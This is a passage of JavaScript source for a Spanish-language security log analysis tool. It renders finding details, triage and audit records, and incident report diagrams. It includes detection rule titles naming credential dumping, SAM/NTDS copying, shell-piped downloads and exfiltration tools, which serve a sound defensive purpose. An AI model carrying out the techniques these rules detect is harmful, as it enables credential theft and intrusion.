    await tick(40);
    const svg = $('sbSvg');
    const png = svg ? await svgToPng(svg, 2) : null;
    const img = png ? await rasterToJpeg(png, 1500, 0.86) : null;
    if (prev) $('mInc').value = prev;
    markDirty('mitre');
    return img;
  } catch (e) { console.warn(e); return null; }
}
function addPdfFig(P, img, caption) {
  if (!img) return;
  caption = tr(caption);
  if (P.y > 215) P.page();
  const w = 92, h = 44;
  P.doc.addImage(img, 'JPEG', 10, P.y, w, h);
  P.doc.setFontSize(7); P.doc.setTextColor(90);
  P.doc.text(caption, 10, P.y + h + 3);
  P.y += h + 8;
}


/* ---------- ficha de hallazgo ---------- */
function openFinding(key) {
  const f = FINDINGS.find((x) => x.key === key); if (!f) return;
  const inc = INCIDENTS.find((i) => i.findings.some((x) => x.key === key));
  const t = TRI[f.key] || { estado: 'Nuevo', nota: '' };
  const vf = t.verif || {};
  const label = findingLabel(f.key);
  const hist = AUDIT.filter((a) => String(a.det || '').includes(label)).slice(-30).reverse();
  const verifHTML = `
    <h3>Verificación y decisiones</h3>
    <div class="row" data-style="justify-content:flex-start;align-items:flex-start">
      <label class="field">Tipo de verificación<select id="vTipo">${VERIF_TIPOS.map((s) => `<option value="${esc(s)}" ${s === (vf.tipo || 'Sin verificar') ? 'selected' : ''}>${esc(s)}</option>`).join('')}</select></label>
      <label class="field">Analista<input id="vPor" value="${esc(vf.por || lsGet('analista', '') || '')}" placeholder="Nombre (lo escribe el analista)"></label>
    </div>
    <label class="field" data-style="display:block;margin-top:6px">Qué se verificó y resultado<textarea id="vDet" rows="3" data-style="width:100%" placeholder="Ej.: revisado con el usuario, sesión confirmada por el gerente">${esc(vf.detalle || '')}</textarea></label>
    <p class="muted small">Último registro: ${vf.t ? fmt(new Date(vf.t)) : '—'}</p>
    <h3>Historial de decisiones</h3>
    <p class="muted small">Bitácora de esta sesión de análisis. Integridad: <span id="bitIntegridad">verificando…</span></p>
    ${hist.length ? `<div class="table-wrap"><table><caption class="sr-only">Historial de decisiones del hallazgo</caption><thead><tr><th scope="col">Fecha/hora</th><th scope="col">Acción</th><th scope="col">Detalle</th></tr></thead><tbody>${hist.map((a) => `<tr><td>${fmt(new Date(a.t))}</td><td>${esc(a.acc)}</td><td>${esc(String(a.det || '').replace(label, '').replace(/^\s*[→·:]\s*/, ''))}</td></tr>`).join('')}</tbody></table></div>` : '<p class="muted">Sin decisiones registradas para este hallazgo.</p>'}`;
  openModal(`${f.id} · ${fx(f).title}`, `
    <div class="row" data-style="justify-content:flex-start"><span class="badge ${f.sev}">${f.sev}</span><button class="pill" type="button" data-cat-steps="${esc(f.cat)}" title="Ver todos los pasos de esta categoría">${esc(f.cat)}</button><button class="pill" type="button" data-tac-steps="${esc(f.tactic)}" title="Ver todos los pasos de esta táctica">${esc(f.tactic)}</button><span class="pill">${fmtN(f.evidenceTotal)} evidencia(s)</span></div>
    <p data-style="margin:10px 0"><b>Qué pasó:</b> ${esc(fx(f).desc)}</p>
    <p><b>Por qué esta criticidad:</b> ${esc(fx(f).justification)}</p>
    ${f.contexto ? `<p><b>${isUiEn() ? 'Asset context' : 'Contexto del activo'}:</b> ${esc(f.contexto.map((c) => (isUiEn() ? ({ 'Equipo crítico': 'critical host', 'Cuenta privilegiada': 'privileged account' })[c] || c : c)).join(', '))} · ${isUiEn() ? 'severity raised one level' : 'criticidad subida un nivel'}</p>` : ''}
    <p><b>Remediación:</b> ${esc(fx(f).accion || (PLAN[f.cat] || {}).c || '')}</p>
    <p><b>MITRE:</b> ${esc(f.mitre.join(', ') || '—')} · <b>Periodo:</b> ${f.t0 ? fmt(f.t0) : '—'} → ${f.t1 ? fmt(f.t1) : '—'}</p>
    <h3>Evidencias (${fmtN(f.evidenceTotal)})</h3>
    ${evTable(f.evidence, 200)}
    <div class="row" data-style="margin-top:8px;justify-content:flex-start">
      ${inc ? `<button class="ghost sm" type="button" data-open-inc="${inc.id}">Ver incidente ${inc.id}</button>` : ''}
      <button class="ghost sm" type="button" data-copy-finding="${esc(f.key)}">⧉ Copiar resumen</button>
      <button class="ghost sm" id="expFindingCsv" type="button">⬇ Evidencias CSV</button>
    </div>
    ${verifHTML}
    <h3>Estado y nota</h3>
    <div class="row" data-style="justify-content:flex-start;align-items:flex-start">
      <label class="field">Estado<select id="fEstado">${ESTADOS.map((s) => `<option value="${esc(s)}" ${s === t.estado ? 'selected' : ''}>${esc(tr(s))}</option>`).join('')}</select></label>
      <label class="field" data-style="flex:1;min-width:240px">Nota<input id="fNota" value="${esc(t.nota || '')}" placeholder="Validación, ticket, comentario…"></label>
    </div>`);
  const est = $('fEstado'), nota = $('fNota');
  auditVerify().then((r) => { const s = $('bitIntegridad'); if (s) s.textContent = r.ok ? 'íntegra' : 'revisar (' + r.issues + ' incidencia(s))'; }).catch(() => {});
  const vTipo = $('vTipo'), vDet = $('vDet'), vPor = $('vPor');
  const saveVerif = () => {
    const det = (vDet.value || '').trim(), por = (vPor.value || '').trim(), tipo = vTipo.value;
    if (tipo === 'Sin verificar' && !det) return;
    TRI[f.key] = { ...(TRI[f.key] || {}), verif: { tipo, detalle: det, por, t: new Date().toISOString() } };
    if (por) lsSet('analista', por);
    auditLog('Verificación de hallazgo', label + ' · ' + tipo + (por ? ' · ' + por : '') + (det ? ': ' + det : ''));
    saveTriageSoon(); markDirty('rep');
    toast('Verificación registrada', 'ok', 1400);
  };
  if (vTipo) vTipo.onchange = saveVerif;
  if (vDet) vDet.onchange = saveVerif;
  if (vPor) vPor.onchange = saveVerif;
  if (est) est.onchange = () => {
    const prevE = (TRI[f.key] || {}).estado || 'Nuevo';
    const mot = pedirMotivo(est.value);
    if (esCierre(est.value) && !mot) { est.value = prevE; return; }
    auditLog('Estado de triage', label + ' → ' + est.value + (mot ? ' (motivo: ' + mot + ')' : ''));
    TRI[f.key] = { ...(TRI[f.key] || {}), estado: est.value, ...(mot ? { motivo: mot } : {}) };
    marcarTiempos(f.key); actualizarPlazo(f.key);
    saveTriageSoon(); markDirty('dash', 'inc', 'triage', 'rep', 'ent');
    updateTriageCounts(); updateSideStats();
    if (currentTab() === 'triage') renderTriage();
    toast('Estado actualizado', 'ok', 1400);
  };
  if (nota) nota.oninput = () => { TRI[f.key] = { ...(TRI[f.key] || {}), nota: nota.value }; saveTriageSoon(); markDirty('rep'); auditNote('tri:' + f.key, 'Nota de hallazgo ' + findingLabel(f.key)); };
  const btn = $('expFindingCsv');
  if (btn) btn.onclick = () => download(`hallazgo_${f.id}_${stamp()}.csv`, toCsv([
    ['Fecha/hora', 'Usuario', 'IP', 'Origen', 'Destino', 'Departamento', 'EventID', 'Acción', 'Proceso', 'Riesgo'],
    ...f.ids.map((id) => EVT[id]).filter(Boolean).map((e) => [e.aprox ? '' : fmt(e.ts), e.user, e.ip, e.host, e.dest, e.dept, e.eid, e.action, e.proc, (FLAG[e.id] || {}).sev || ''])
  ]));
}


/* =========================================================
   Informe: versión ejecutiva y versión técnica con diagramas
   ========================================================= */
let reportMode = lsGet('reportMode', 'ejecutivo') === 'tecnico' ? 'tecnico' : 'ejecutivo';
function ruleTitleEn(t) { return RULE_TITLE_EN[t] || t; }
const RULE_TITLE_EN = {
 'Binario del sistema usado para descargar o ejecutar': 'System binary used to download or execute',
 'Borrado de registros de eventos': 'Event log cleared',
 'Archivado de datos antes de su salida': 'Data archived before it leaves the host',
 'Descarga que se ejecuta directamente en una shell': 'Download executed directly in a shell',
 'Comando codificado ejecutado en una shell': 'Encoded command executed in a shell',
 'Persistencia por cron o servicio systemd': 'Persistence through a cron job or systemd service',
 'Cuenta local creada o añadida a un grupo privilegiado': 'Local account created or added to a privileged group',
 'Persistencia con launchd en macOS': 'launchd persistence on macOS',
 'Acceso al llavero de macOS': 'macOS keychain access',
 'Ejecución de AppleScript': 'AppleScript execution',
 'Ejecución desde un directorio temporal': 'Execution from a temporary directory',
 'Borrado del historial de comandos': 'Command history deleted',
 'Vaciado de registros del sistema (Linux/macOS)': 'System logs emptied (Linux/macOS)',
 'Clave SSH añadida o modificada': 'SSH key added or changed',
 'Cambio en la configuración de sudo': 'sudo configuration changed',
 'Carga de módulo de kernel': 'Kernel module loaded',
 'Escritura directa en /etc/passwd, /etc/shadow o /etc/group': 'Direct write to /etc/passwd, /etc/shadow or /etc/group',
 'Eliminación de la marca de cuarentena de macOS': 'macOS quarantine flag removed',
 'Modificación de los permisos de privacidad de macOS (TCC)': 'macOS privacy permissions (TCC) changed',
 'Copia de bases de credenciales (SAM/NTDS)': 'Credential database copy (SAM/NTDS)',
 'Creación de cuenta o adición a administradores': 'Account creation or addition to administrators',
 'Desactivación de defensas del sistema': 'System defenses disabled',
 'Descarga o ejecución remota desde PowerShell': 'Remote download or execution from PowerShell',
 'Ejecución remota de comandos': 'Remote command execution',
 'Eliminación de copias de respaldo o recuperación': 'Backup or recovery copies deleted',
 'Enumeración de dominio o directorio activo': 'Domain or Active Directory enumeration',
 'Herramienta de sincronización o exfiltración': 'Synchronization or exfiltration tool',
 'Instalación o modificación de servicio': 'Service installation or modification',
 'Intento de detener servicios de seguridad': 'Attempt to stop security services',
 'Posible persistencia (tarea programada o clave Run)': 'Possible persistence (scheduled task or Run key)',
 'Posible volcado de credenciales': 'Possible credential dumping',
 'PowerShell con comando codificado': 'PowerShell with encoded command',
 'Reconocimiento del sistema': 'System reconnaissance'
};
const RISK_TEXT_EN = {
  'Crítico': 'There is evidence of successful access and high-impact activity. It requires immediate containment and escalation.',
  'Alto': 'There is relevant risk activity that should be investigated with priority before it escalates.',
  'Medio': 'There are signals that need validation; the impact is not confirmed yet.',
  'Bajo': 'The signals are low criticality; monitoring and validation are recommended.',
  'Sin hallazgos': 'No findings with the current rules.'
};
const RISK_TEXT = {
  'Crítico': 'Hay evidencia de acceso exitoso y actividad de alto impacto. Requiere contención inmediata y escalamiento.',
  'Alto': 'Hay actividad de riesgo relevante que debe investigarse con prioridad antes de que escale.',
  'Medio': 'Hay señales que requieren validación; el impacto todavía no está confirmado.',
  'Bajo': 'Las señales son de baja criticidad; se recomienda monitoreo y validación.',
  'Sin hallazgos': 'No se identificaron señales con las reglas actuales. Esto no garantiza que no haya ocurrido nada: depende de los registros disponibles.'
};
const REP_STAGES = [
  { label: 'Entrada', tactics: ['Reconnaissance', 'Resource Development', 'Initial Access'], icon: 'door' },
  { label: 'Ejecución', tactics: ['Execution', 'Persistence'], icon: 'terminal' },
  { label: 'Acceso', tactics: ['Credential Access', 'Privilege Escalation', 'Stealth', 'Defense Impairment'], icon: 'key' },
  { label: 'Movimiento', tactics: ['Discovery', 'Lateral Movement', 'Collection', 'Command and Control'], icon: 'network' },
  { label: 'Impacto', tactics: ['Exfiltration', 'Impact', 'Other'], icon: 'alert' }
];
const REP_ICONS = {
  door: '<path d="M6 3h12v18H6z"/><path d="M14 12h.01"/>',
  terminal: '<rect x="3" y="4" width="18" height="16" rx="2"/><path d="M7 9l3 3-3 3M13 15h4"/>',
  key: '<circle cx="8" cy="12" r="4"/><path d="M12 12h9M18 12v3M15.5 12v2"/>',
  network: '<rect x="9" y="3" width="6" height="5" rx="1"/><rect x="2" y="16" width="6" height="5" rx="1"/><rect x="16" y="16" width="6" height="5" rx="1"/><path d="M12 8v4M5 16v-4h14v4"/>',
  alert: '<path d="M12 3l9 17H3z"/><path d="M12 9v5M12 17h.01"/>'
};

function riskText(level) { if (isUiEn()) return RISK_TEXT_EN[level] || RISK_TEXT_EN['Sin hallazgos']; return RISK_TEXT[level] || RISK_TEXT['Sin hallazgos']; }
function riskReasons(inc) {
  if (!inc) return [];
  if (isUiEn()) return riskReasonsEn(inc);
  const r = [];
  if (inc.hasSuccess) r.push('se observó al menos un inicio de sesión exitoso');
  if (inc.ips.some((ip) => !isPrivate(ip))) r.push('participa un origen externo');
  if (inc.hosts.some((h) => /SRV|DC|DB|FS|WEB|SQL|APP/i.test(h))) r.push('incluye servidores críticos');
  if (inc.findings.some((f) => f.tactic === 'Impact')) r.push('hay acciones de impacto sobre los sistemas');
  return r;
}
function plural(n, s, p) { return `${fmtN(n)} ${n === 1 ? s : p}`; }
function prioritizedActions() {
  const top = INCIDENTS[0];
  const en = isUiEn();
  if (!top) return en ? { now: RECS_EN.slice(0, 3), next: RECS_EN.slice(3, 5), prevent: RECS_EN.slice(5) } : { now: RECS.slice(0, 3), next: RECS.slice(3, 5), prevent: RECS.slice(5) };
  const r = en ? remediacionEn(top) : remediacion(top);
  return {
    now: uniq(r.contener).slice(0, 5),
    next: uniq(r.investigar).slice(0, 5),
    prevent: uniq(r.prevenir).slice(0, 5)
  };
}
function triageState() {
  const c = {};
  ESTADOS.forEach((s) => { c[s] = 0; });
  FINDINGS.forEach((f) => { c[estadoFinding(f.key)] = (c[estadoFinding(f.key)] || 0) + 1; });
  return c;
}
function stageColor(sev) { return COL[sev] || '#94a3b8'; }
function diagramaAtaque(inc) {
  if (!inc) return '';
  const critical = inc.findings.filter((f) => f.sev === 'Crítico' || f.sev === 'Alto');
  const use = critical.length ? critical : inc.findings;
  const stages = REP_STAGES.map((s) => {
    const fs = use.filter((f) => s.tactics.includes(f.tactic));
    const sev = fs.reduce((m, f) => SEV[f.sev] > SEV[m] ? f.sev : m, 'Bajo');
    const times = fs.map((f) => +f.t0).filter((n) => isFinite(n));
    return { ...s, fs, sev, count: fs.length, t0: times.length ? new Date(arrMin(times)) : null };
  }).filter((s) => s.fs.length);
  if (!stages.length) {
    return `<svg viewBox="0 0 1120 110" width="1120" height="110" role="img" aria-label="Sin señales críticas para diagramar"><rect width="1120" height="110" fill="#ffffff"/><text x="560" y="56" text-anchor="middle" fill="#475569" font-size="13">No hay señales críticas o altas para dibujar la ruta.</text></svg>`;
  }
  const W = 1120, H = 250, GAP = 26;
  const BW = Math.min(206, Math.floor((W - 44 - (stages.length - 1) * GAP) / stages.length));
  const BH = 168;
  const START = (W - (stages.length * BW + (stages.length - 1) * GAP)) / 2, Y = 48;
  let s = `<svg viewBox="0 0 ${W} ${H}" width="${W}" height="${H}" role="img" aria-label="Ruta crítica del incidente" font-family="system-ui,Segoe UI,sans-serif">
  <defs><marker id="repArrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#94a3b8"/></marker></defs>
  <rect x="0" y="0" width="${W}" height="${H}" fill="#ffffff"/>
  <text x="22" y="27" fill="#0f172a" font-size="11" font-weight="800" letter-spacing="1">RUTA CRÍTICA · SOLO SEÑALES CRÍTICAS Y ALTAS</text>
  <text x="${W - 22}" y="27" fill="#64748b" font-size="9" text-anchor="end">${esc(inc.id)} · ${esc(inc.sev)}</text>`;
  stages.forEach((st, i) => {
    const x = START + i * (BW + GAP);
    const c = stageColor(st.sev);
    s += `<g>
      <rect x="${x}" y="${Y}" width="${BW}" height="${BH}" rx="14" fill="#ffffff" stroke="${c}" stroke-width="2"/>
      <circle cx="${x + 24}" cy="${Y + 24}" r="14" fill="${c}"/>
      <text x="${x + 24}" y="${Y + 28}" text-anchor="middle" font-size="11" font-weight="900" fill="#0b1020">${i + 1}</text>
      <g transform="translate(${x + BW - 40},${Y + 13})" fill="none" stroke="${c}" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">${REP_ICONS[st.icon]}</g>
      <text x="${x + 14}" y="${Y + 66}" fill="#0f172a" font-size="16" font-weight="800">${esc(st.label)}</text>
      <text x="${x + 14}" y="${Y + 88}" fill="#475569" font-size="10">${plural(st.count, 'señal', 'señales')}</text>
      <text x="${x + 14}" y="${Y + 106}" fill="#64748b" font-size="9">${st.t0 ? fmt(st.t0).slice(5, 16) : 'sin fecha'}</text>
      <text x="${x + 14}" y="${Y + 138}" fill="#64748b" font-size="8.5">${esc(uniq(st.fs.flatMap((f) => f.mitre)).slice(0, 2).join(' · '))}</text>
    </g>`;
    if (i < stages.length - 1) s += `<line x1="${x + BW + 3}" y1="${Y + 84}" x2="${x + BW + GAP - 4}" y2="${Y + 84}" stroke="#94a3b8" stroke-width="1.4" marker-end="url(#repArrow)"/>`;
  });
  s += `<text x="22" y="${H - 12}" fill="#64748b" font-size="8.5">${isUiEn() ? 'Stages without critical or high signals are omitted. The order follows the tactical sequence, not necessarily the exact time.' : 'Se omiten las etapas sin señales críticas o altas. El orden sigue la secuencia táctica, no necesariamente la hora exacta.'}${critical.length ? '' : (isUiEn() ? ' No critical/high signals: the most relevant ones are shown.' : ' No había señales críticas/altas: se usa la mejor evidencia disponible.')}</text></svg>`;
  return s;
}
function lateralFinding(inc) {
  if (!inc) return null;
  const list = inc.findings.filter((f) => f.tactic === 'Lateral Movement' || f.cat === 'Movimiento lateral');
  return list.sort((a, b) => (SEV[b.sev] - SEV[a.sev]) || ((b.evidenceTotal || 0) - (a.evidenceTotal || 0)))[0] || null;
}
function diagramaLateral(inc) {
  const f = lateralFinding(inc);
  if (!f) return '';
  const hosts = uniq(f.hosts || []).slice(0, 3);
  if (!hosts.length) return '';
  const start = (f.users || [])[0] || (f.ips || [])[0] || 'origen';
  const W = 1120, H = 160, n = Math.min(3, hosts.length);
  const boxW = n >= 3 ? 220 : 250, gap = 60;
  const startX = 40, startW = 210;
  const hostX = startX + startW + gap;
  const step = n > 1 ? (W - hostX - 40 - (n - 1) * 20) / n : 260;
  let s = `<svg viewBox="0 0 ${W} ${H}" width="${W}" height="${H}" role="img" aria-label="Movimiento lateral esencial" font-family="system-ui,Segoe UI,tahoma,sans-serif">
  <defs><marker id="latArrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#f97316"/></marker></defs>
  <rect width="${W}" height="${H}" fill="#ffffff"/>
  <text x="22" y="25" fill="#0f172a" font-size="11" font-weight="800" letter-spacing="1">MOVIMIENTO LATERAL ESENCIAL</text>
  <text x="${W - 22}" y="25" fill="#64748b" font-size="9" text-anchor="end">${esc(f.id)} · ${esc(f.sev)}</text>
  <text x="22" y="44" fill="#64748b" font-size="9">Solo el hallazgo de lateralidad con más evidencia; no se dibujan todas las conexiones.</text>
  <rect x="${startX}" y="70" width="${startW}" height="54" rx="12" fill="#fff7ed" stroke="#f97316" stroke-width="1.8"/>
  <text x="${startX + 14}" y="92" fill="#9a3412" font-size="10" font-weight="800">CUENTA / ORIGEN</text>
  <text x="${startX + 14}" y="110" fill="#0f172a" font-size="12" font-weight="700">${esc(shortTxt(start, 24))}</text>`;
  hosts.forEach((h, i) => {
    const x = hostX + i * (step + 20);
    const y = 70;
    const kind = hostKind(h) === 'server' ? 'SERVIDOR' : 'EQUIPO';
    s += `<line x1="${i === 0 ? startX + startW + 4 : hostX + (i - 1) * (step + 20) + boxW}" y1="${y + 27}" x2="${x - 6}" y2="${y + 27}" stroke="#f97316" stroke-width="2" marker-end="url(#latArrow)"/>
      <rect x="${x}" y="${y}" width="${boxW}" height="54" rx="12" fill="#ffffff" stroke="#cbd5e1" stroke-width="1.5"/>
      <text x="${x + 14}" y="${y + 22}" fill="#64748b" font-size="9" font-weight="800">${esc(kind)}</text>
      <text x="${x + 14}" y="${y + 41}" fill="#0f172a" font-size="12" font-weight="700">${esc(shortTxt(h, 22))}</text>`;
  });
  s += `<text x="22" y="${H - 12}" fill="#64748b" font-size="8.5">${esc(shortTxt(fx(f).title, 120))}</text></svg>`;
  return s;
}
function diagramaSeveridadHtml() {
  const c = generalRisk().c;
  const max = Math.max(1, ...Object.values(c));
  return `<div class="rep-sev-bars">${['Crítico', 'Alto', 'Medio', 'Bajo'].map((s) => `<div class="rep-sev-bar"><span>${s}</span><div class="track"><div class="fill" data-style="width:${(c[s] / max * 100).toFixed(0)}%;background:${COL[s]}"></div></div><b>${c[s]}</b></div>`).join('')}</div>`;
}
function riskMeterHtml(score, level) {
  return `<div class="risk-meter"><div data-style="width:${clamp(score, 3, 100)}%"></div></div><div class="row" data-style="justify-content:space-between"><span class="badge ${level}">${level}</span><span class="muted small">${score}/100 · riesgo calculado</span></div>`;
}
function topIncidentsTable() {
  if (!INCIDENTS.length) return `<p class="muted">${tr('No se formaron incidentes.')}</p>`;
  return `<div class="table-wrap"><table><thead><tr><th>${tr('Caso')}</th><th>${tr('Gravedad')}</th><th>${tr('Qué se observó')}</th><th>${tr('Acción sugerida')}</th></tr></thead><tbody>
    ${INCIDENTS.slice(0, 4).map((i) => `<tr data-inc="${i.id}"><td><b>${i.id}</b></td><td><span class="badge ${i.sev}">${tr(i.sev)}</span></td><td>${esc(plainIncidentTitle(i))}</td><td>${esc((isUiEn() ? decideEn : decide)(i).nivel)}</td></tr>`).join('')}
  </tbody></table></div>`;
}
function factsHtml() {
  const r = generalRisk();
  return `<div class="rep-facts">
    <div class="rep-fact"><span>${tr('Organización')}</span><b>${esc(tr(entidadNombre()))}</b></div>
    <div class="rep-fact"><span>${tr('Fecha del informe')}</span><b>${fmt(new Date())}</b></div>
    <div class="rep-fact"><span>${tr('Riesgo general')}</span><b>${tr(r.general)} · ${r.score}/100</b></div>
    <div class="rep-fact"><span>${tr('Casos / señales')}</span><b>${INCIDENTS.length} / ${FINDINGS.length}</b></div>
    <div class="rep-fact"><span>${tr('Estado')}</span><b>${INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length} ${isUiEn() ? 'open' : 'abierto(s)'}</b></div>
  </div>`;
}
function recommendationGrid() {
  const a = prioritizedActions();
  const list = (arr) => arr.map((x) => `<li>${esc(x)}</li>`).join('');
  return `<div class="g3">
    <div class="exec-card"><b>${tr('Ahora · contención')}</b><ol class="small">${list(a.now)}</ol></div>
    <div class="exec-card"><b>${tr('24–72 h · investigación')}</b><ol class="small">${list(a.next)}</ol></div>
    <div class="exec-card"><b>${tr('Prevención')}</b><ol class="small">${list(a.prevent)}</ol></div>
  </div>`;
}
function statusHtml() {
  const c = triageState();
  const pend = pbPendientes();
  return `<div class="mini-kpis">
    ${ESTADOS.map((s) => `<div class="mini-kpi"><span>${tr(s)}</span><b>${c[s]}</b></div>`).join('')}
    <div class="mini-kpi"><span>${tr('Pasos de playbook pendientes')}</span><b>${pend}</b></div>
  </div>`;
}
function glossaryHtml() {
  return `<dl class="glossary">
    <dt>Incidente</dt><dd>Conjunto de señales relacionadas por las mismas cuentas, equipos o ventana de tiempo.</dd>
    <dt>Señal / hallazgo</dt><dd>Coincidencia de una regla de detección con uno o más eventos.</dd>
    <dt>MITRE ATT&amp;CK</dt><dd>Catálogo público de tácticas y técnicas usadas por atacantes. Se usa para ordenar la secuencia.</dd>
    <dt>IoC</dt><dd>Indicador de compromiso: IP, dominio, URL, hash o cuenta que conviene investigar.</dd>
    <dt>MFA</dt><dd>Segundo factor de autenticación además de la contraseña.</dd>
    <dt>RDP</dt><dd>Escritorio remoto de Windows.</dd>
    <dt>Riesgo 0–100</dt><dd>Puntaje que combina gravedad, acceso exitoso, origen externo y criticidad de los equipos.</dd>
  </dl>`;
}
function qualityTable() {
  const q = calidad(), t = tiempos();
  const fmtT = (h) => h === null ? 'no disponible' : h < 1 ? `${Math.round(h * 60)} min` : `${h.toFixed(1)} h`;
  return `<div class="table-wrap"><table><tbody>
    <tr><th scope="row" data-style="width:220px">Archivo</th><td>${esc(srcName || 'demo')} · ${fmtBytes(FILE_SIZE)}</td></tr>
    <tr><th scope="row">Hojas procesadas</th><td>${esc(SHEETS.map((s) => `${s.name} (${fmtN(s.rows)} filas)`).join(' · ') || '—')}</td></tr>
    <tr><th scope="row">Registros</th><td>${fmtN(q.total)} · ${fmtN(q.flagged)} con señal · ${fmtN(q.ignorados)} excluidos</td></tr>
    <tr><th scope="row">Rango temporal</th><td>${q.range ? `${fmt(q.range.from)} → ${fmt(q.range.to)}` : 'sin fechas válidas'}</td></tr>
    <tr><th scope="row">Columnas faltantes</th><td>${esc(q.faltan.join(', ') || 'ninguna')}</td></tr>
    <tr><th scope="row">MTTD / MTTR</th><td>${fmtT(t.mttd)} / ${fmtT(t.mttr)}</td></tr>
    <tr><th scope="row">Huella del archivo (SHA-256)</th><td><code data-style="word-break:break-all">${esc(FILE_HASH || 'no disponible')}</code></td></tr>
  </tbody></table></div>`;
}
function techAnnexHtml(open = false) {
  const q = calidad();
  return `<details class="tech-annex" ${open ? 'open' : ''}>
    <summary>${tr('Anexo técnico · evidencia, hallazgos y metodología')}</summary>
    <div class="annex-body">
      <h3>${tr('Metadatos y calidad de datos')}</h3>
      ${qualityTable()}
      <h3>${tr('Incidentes y hallazgos')}</h3>
      ${INCIDENTS.map((i) => `<div class="rep-section">
        <h4>${i.id} · ${esc(i.title)} <span class="badge ${i.sev}">${i.sev}</span> <span class="muted small">riesgo ${i.risk}/100</span></h4>
        <div class="table-wrap"><table><tbody>${fichaInterna(i).map(([k, v]) => `<tr><th scope="row" data-style="width:210px">${esc(tr(k))}</th><td>${esc(v)}</td></tr>`).join('')}</tbody></table></div>
        <p class="muted small" data-style="margin:6px 0">${tr('Cadena:')} ${i.tactics.map((t) => { const pl = tacPlain(t, ''); return esc(pl && pl.toLowerCase() !== String(t).toLowerCase() ? `${t} (${pl})` : t); }).join(' → ') || '—'}</p>
        ${i.findings.map((f0) => { const f = Object.assign({}, f0, fx(f0)); return `<div class="annex-finding" data-style="border-left-color:${COL[f.sev]}">
          <b>${f.id} · [${f.sev}] ${esc(f.title)}</b> <span class="muted small">· ${esc(f.tactic)} · ${esc(f.mitre.join(', ') || '—')} · ${fmtN(f.evidenceTotal)} ${tr('evidencia(s)')}</span>
          <p><b>${tr('Qué pasó:')}</b> ${esc(f.desc)}</p>
          <p><b>${tr('Por qué esta criticidad:')}</b> ${esc(f.justification)}</p>
          <p><b>${tr('Remediación:')}</b> ${esc(f.accion || (PLAN[f.cat] || {}).c || '')}</p>
          ${evTable(f.evidence, 3)}
        </div>`; }).join('')}
        <h4 data-style="margin-top:10px">${tr('Plan de acción')}</h4>
        ${planFases(i).map(([fase, items]) => `<b class="muted small">${esc(fase)}</b><ol class="small">${items.map((x) => `<li>${esc(x)}</li>`).join('')}</ol>`).join('')}
      </div>`).join('') || `<p>${tr('No se formaron incidentes.')}</p>`}
      <h3>${tr('Indicadores de compromiso')}</h3>
      ${Object.entries(IOC).map(([k, v]) => `<p class="small"><b>${esc(k)}:</b> ${v.length ? v.slice(0, 30).map(esc).join(', ') + (v.length > 30 ? ` … (+${v.length - 30})` : '') : '—'}</p>`).join('')}
      <h3>Glosario</h3>
      ${glossaryHtml()}
      <h3>Limitaciones</h3>
      <ul class="small">
        <li>El análisis es basado en reglas y en los registros disponibles; no confirma por sí solo un compromiso ni sustituye la validación de un analista.</li>
        <li>Las fechas se interpretan en la hora local del navegador y los eventos sin fecha válida se omiten de las detecciones temporales.</li>
        <li>No se consultan fuentes externas de reputación de forma automática; los enlaces son manuales y opcionales.</li>
        <li>La ausencia de evidencia puede deberse a que el SIEM no exportó esos eventos, no a que no hayan ocurrido.</li>
      </ul>
      <p class="muted small">Calidad: ${q.faltan.length ? `faltan columnas (${esc(q.faltan.join(', '))})` : 'columnas clave completas'} · ${fmtN(q.sinFecha)} fila(s) sin fecha · ${fmtN(q.ignorados)} excluida(s) por allowlist.</p>
    </div>
  </details>`;
}
function accionesRealizadasEn(inc) {
  const st = inc.findings.map((f) => estadoFinding(f.key));
  const cnt = (x) => st.filter((y) => y === x).length;
  const partes = [`Triage: ${cnt('Nuevo')} new, ${cnt('En investigación')} under investigation, ${cnt('Confirmado')} confirmed, ${cnt('Falso positivo')} false positive, ${cnt('Cerrado')} closed.`];
  const steps = pbSteps(inc);
  const done = PB[inc.key] || {};
  const hechos = steps.filter((x) => done[fnv(x)]).length;
  partes.push(`Playbook: ${hechos} of ${steps.length} steps marked as completed.`);
  const notas = inc.findings.map((f) => (TRI[f.key] || {}).nota).filter(Boolean);
  if (notas.length) partes.push('Analyst notes: ' + notas.join(' | '));
  const cont = CONT[inc.key] || [];
  if (cont.length) partes.push('Containment recorded: ' + cont.map((c) => `${c.accion} on ${c.objetivo} (${fmt(new Date(c.t))}${c.por ? ', ' + c.por : ''})`).join('; ') + '.');
  return partes.join(' ');
}
function summaryNow() { return isUiEn() ? execSummaryTextEn() : execSummaryText(); }
function execReportHtml() {
  const r = generalRisk(), top = INCIDENTS[0];
  return `${top ? `<div class="rep-cover">
    <div class="rep-kicker">${tr('Informe ejecutivo · uso interno · confidencial')}</div>
    <h2>${tr('Incidente de seguridad:')} ${esc(plainIncidentTitle(top))}</h2>
    <p class="muted small" data-style="margin:0 0 8px">${tr('Nombre técnico:')} ${esc(top.title)}</p>
    <p class="rep-lead">${esc(iaResumen || summaryNow())}</p>
    ${factsHtml()}
  </div>` : `<div class="rep-cover"><div class="rep-kicker">${tr('Informe ejecutivo')}</div><h2>${tr('Sin incidentes relevantes')}</h2><p class="rep-lead">${esc(summaryNow())}</p>${factsHtml()}</div>`}

  <div class="rep-section"><h3>${tr('1. Qué necesita saber')}</h3><div class="exec-grid">
    ${execBullets().map(([t, d]) => `<div class="exec-card"><b>${esc(t)}</b><p>${esc(d)}</p></div>`).join('')}
  </div></div>

  <div class="rep-section"><h3>${tr('2. Nivel de riesgo')}</h3>
    ${riskMeterHtml(r.score, r.general)}
    <p class="small" data-style="margin-top:8px">${esc(riskText(r.general))}</p>
    ${top ? `<p class="small muted">${riskSentence(top)}</p>` : ''}
    <div class="rep-section" data-style="margin-top:10px"><h3>${tr('Distribución de señales por gravedad')}</h3>${diagramaSeveridadHtml()}</div>
  </div>

  <div class="rep-section"><h3>${tr('3. Cómo ocurrió')}</h3>
    <p class="small">${tr('La ruta crítica muestra solo las señales críticas y altas. El movimiento lateral se resume en una sola línea con los destinos esenciales, no en todas las conexiones.')}</p>
    <div class="diagram-wrap">${diagramaAtaque(top)}</div>
